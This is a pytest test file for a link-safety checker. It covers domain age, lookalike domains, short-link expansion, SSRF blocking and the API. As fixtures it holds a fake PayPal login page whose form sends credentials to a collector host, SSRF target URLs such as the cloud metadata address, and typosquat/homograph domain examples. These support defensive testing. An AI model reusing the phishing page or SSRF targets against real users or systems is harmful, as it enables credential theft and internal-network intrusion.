"""Link Check tests (TOOLS_BUILD_SPEC §2 'Done when'): offline, with mocked RDAP / crt.sh / DNS / pages."""
import json
from datetime import datetime, timedelta, timezone

import httpx
import pytest

from core import netsafe
from engines.linkcheck.checks import Ctx, check, lookalike, split_host
from engines.linkcheck.lists import Lists

NOW = datetime(2026, 12, 12, tzinfo=timezone.utc)
PUBLIC = lambda h, p: ["93.184.216.34"]  # noqa: E731


def rdap_json(created, registrar="Example Registrar"):
    return {"events": [{"eventAction": "registration", "eventDate": created.isoformat()},
                       {"eventAction": "expiration", "eventDate": (created + timedelta(days=365 * 12)).isoformat()}],
            "entities": [{"roles": ["registrar"], "vcardArray": ["vcard", [["fn", {}, "text", registrar]]]}],
            "nameservers": [{"ldhName": "NS1.EXAMPLE.NET"}], "status": ["active"]}


LOGIN_PAGE = b"""<html><head><title>PayPal: Log in to your account</title></head><body>
<form action="https://collector-xyz.top/p.php" method="post"><input type="email" name="login_email">
<input type="password" name="login_password"><button>Log In</button></form></body></html>"""
GOOGLE_PAGE = b"<html><head><title>Google</title></head><body><form action='/search'><input name=q></form></body></html>"


def make_world(domains):
    """domains: {host: dict(created=, page=bytes|None, redirect=url|None, certs=[date strings])}"""
    def handler(req):
        h = req.url.host
        if h == "rdap.org":
            d = req.url.path.rsplit("/", 1)[-1]
            if d in domains and domains[d].get("created"):
                return httpx.Response(200, json=rdap_json(domains[d]["created"]))
            return httpx.Response(404)
        if h == "crt.sh":
            d = req.url.params.get("q")
            certs = domains.get(d, {}).get("certs", [])
            return httpx.Response(200, content=json.dumps([{"not_before": c} for c in certs]).encode())
        spec = domains.get(h)
        if spec is None:
            return httpx.Response(404)
        if spec.get("redirect"):
            return httpx.Response(301, headers={"location": spec["redirect"]})
        if spec.get("download"):
            return httpx.Response(200, headers={"content-type": "application/vnd.android.package-archive"}, content=b"PK")
        return httpx.Response(200, headers={"content-type": "text/html"}, content=spec.get("page") or b"<html></html>")

    def dns(name, rtype):
        base = name
        if base not in domains and not any(base.endswith("." + d) for d in domains):
            raise LookupError(name)
        return {"A": ["93.184.216.34"], "AAAA": [], "MX": ["10 mx.example.net"], "NS": ["ns1.example.net"]}[rtype]

    lists = Lists(directory=None)
    lists.urls, lists.hosts = {}, {}
    lists.rank = {"google.com": 1, "paypal.com": 30, "bit.ly": 500, "example.org": 50000}
    lists.available = []
    return Ctx(transport=httpx.MockTransport(handler), resolver=PUBLIC, dns=dns, now=NOW, lists=lists, gsb=False)


def test_google_is_safe():
    ctx = make_world({"google.com": {"created": datetime(1997, 9, 15, tzinfo=timezone.utc), "page": GOOGLE_PAGE,
                                     "certs": ["2013-03-01T00:00:00"]},
                      "www.google.com": {"page": GOOGLE_PAGE}})
    r = check("https://www.google.com", ctx)
    assert r["verdict"] == "Safe" and r["score"] >= 90
    assert r["domain"]["registered"] == "1997-09-15" and r["domain"]["registrar"] == "Example Registrar"
    assert any("29 years ago" in x["text"] for x in r["reasons"])


def test_fresh_scam_domain_is_dangerous():
    ctx = make_world({"paypa1-secure-login.top": {"created": NOW - timedelta(days=5), "page": LOGIN_PAGE,
                                                 "certs": [(NOW - timedelta(days=4)).isoformat()]}})
    r = check("paypa1-secure-login.top/signin", ctx)
    assert r["verdict"] == "Dangerous" and r["score"] < 20
    texts = " | ".join(x["text"] for x in r["reasons"])
    assert "Registered 5 days ago" in texts and "Imitates PayPal" in texts
    assert "Pretends to be PayPal" in texts and "another site" in texts


def test_bitly_is_expanded_and_judged_on_destination():
    ctx = make_world({"bit.ly": {"created": datetime(2008, 1, 1, tzinfo=timezone.utc), "redirect": "https://www.google.com/"},
                      "google.com": {"created": datetime(1997, 9, 15, tzinfo=timezone.utc)},
                      "www.google.com": {"page": GOOGLE_PAGE}})
    r = check("https://bit.ly/3abcXYZ", ctx)
    assert r["final_url"] == "https://www.google.com/"
    assert [h["status"] for h in r["redirects"]] == [301, 200]
    assert any(x["text"] == "Short link expanded" and "www.google.com" in x["detail"] for x in r["reasons"])
    assert r["verdict"] == "Safe"


@pytest.mark.parametrize("url", ["http://127.0.0.1", "http://169.254.169.254/latest/meta-data/", "http://[::1]:80/",
                                 "http://localhost:8080", "http://10.0.0.1", "http://0x7f000001/"])
def test_ssrf_refused(url):
    with pytest.raises(netsafe.BlockedURL):
        check(url, make_world({}))


def test_redirect_into_private_network_is_dangerous():
    ctx = make_world({"evil.example": {"created": NOW - timedelta(days=400), "redirect": "http://169.254.169.254/latest"}})
    r = check("http://evil.example/", ctx)
    assert r["verdict"] == "Dangerous" and r["score"] <= 5


def test_known_bad_list_forces_dangerous():
    ctx = make_world({"old-shop.example": {"created": datetime(2010, 1, 1, tzinfo=timezone.utc)}})
    ctx.lists.urls = {"old-shop.example/promo": "openphish"}
    ctx.lists.hosts = {"old-shop.example": "openphish"}
    r = check("https://old-shop.example/promo/", ctx)
    assert r["verdict"] == "Dangerous" and r["reasons"][0]["text"].startswith("On the openphish")


def test_apk_download_and_raw_ip():
    ctx = make_world({"parcel-track.click": {"created": NOW - timedelta(days=60), "download": True}})
    r = check("http://parcel-track.click/dhl.apk", ctx)
    t = " | ".join(x["text"] for x in r["reasons"])
    assert "Starts a file download" in t and r["verdict"] == "Dangerous"
    r2 = check("http://93.184.216.34/login", make_world({}))
    assert any(x["text"] == "Uses a raw IP address" for x in r2["reasons"])


@pytest.mark.parametrize("host,expect", [
    ("xn--pypal-4ve.com", "Imitates PayPal"),          # Cyrillic а
    ("rnicrosoft.com", "Imitates Microsoft"),           # rn -> m
    ("paypal.com.secure-check.xyz", "Imitates PayPal"),  # brand in subdomain
    ("amazon-refund-center.com", "Imitates Amazon"),     # combo-squat
    ("netfllix.com", "Imitates Netflix"),               # typo
    ("paypal.com", None), ("pineapple-store.com", None), ("chasebank-help.net", None),
])
def test_lookalikes(host, expect):
    rs = lookalike(split_host(f"https://{host}/"), {"paypal.com": 30, "google.com": 1})
    if expect is None:
        assert not any(r.text.startswith("Imitates") for r in rs), rs
    else:
        assert any(r.text == expect for r in rs), rs


def test_platform_hosting_gets_no_age_credit():
    ctx = make_world({"github.io": {"created": datetime(2008, 1, 1, tzinfo=timezone.utc)},
                      "paypal-verify.github.io": {"page": LOGIN_PAGE}})
    r = check("https://paypal-verify.github.io/", ctx)
    t = " | ".join(x["text"] for x in r["reasons"])
    assert "free platform" in t and "Registered" not in t and r["verdict"] == "Dangerous"


# ---------------- API ----------------
@pytest.fixture()
def lc_client(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from core import db
    url = f"sqlite:///{tmp_path / 'lc.db'}"
    db.init_db(url)
    from web import app as appmod
    from web.deps import get_session
    import products.shield.linkcheck.api as lapi

    def _s():
        s = db.make_session(url)
        try:
            yield s
        finally:
            s.close()
    appmod.app.dependency_overrides[get_session] = _s
    world = make_world({"google.com": {"created": datetime(1997, 9, 15, tzinfo=timezone.utc), "page": GOOGLE_PAGE}})
    monkeypatch.setattr(lapi, "check", lambda u: check(u, world))
    lapi.limit.hits.clear()
    yield TestClient(appmod.app)
    appmod.app.dependency_overrides.clear()


def test_api_check_share_and_ssrf(lc_client):
    r = lc_client.get("/api/check", params={"url": "https://google.com"})
    assert r.status_code == 200 and r.json()["verdict"] == "Safe" and "share_id" not in r.json()
    for bad in ("http://127.0.0.1", "http://169.254.169.254/latest/meta-data/"):
        r = lc_client.post("/api/check", json={"url": bad})
        assert r.status_code == 400 and "private or internal" in r.json()["detail"]
    r = lc_client.post("/api/check", json={"url": "https://google.com", "share": True})
    sid = r.json()["share_id"]
    assert lc_client.get(f"/api/r/{sid}").json()["score"] == r.json()["score"]
    assert "Link Check" in lc_client.get(f"/r/{sid}").text
    assert lc_client.get("/api/r/nope").status_code == 404


def test_api_rate_limit(lc_client):
    codes = [lc_client.get("/api/check", params={"url": "https://google.com"}).status_code for _ in range(22)]
    assert codes[:20] == [200] * 20 and codes[-1] == 429
